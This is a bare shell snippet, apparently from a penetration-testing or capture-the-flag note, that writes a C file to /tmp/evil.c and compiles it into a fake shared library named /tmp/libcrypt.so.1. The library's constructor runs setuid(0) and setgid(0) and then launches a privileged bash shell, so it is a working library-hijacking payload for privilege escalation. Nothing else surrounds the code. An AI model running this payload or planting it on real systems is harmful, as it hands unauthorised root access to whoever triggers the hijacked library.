cat > /tmp/evil.c << EOF
#include <stdio.h>
#include <stdlib.h>

void __attribute__((constructor)) init() {
    setuid(0);
    setgid(0);
    system("/bin/bash -p");
}
EOF

gcc -shared -fPIC -o /tmp/libcrypt.so.1 /tmp/evil.c
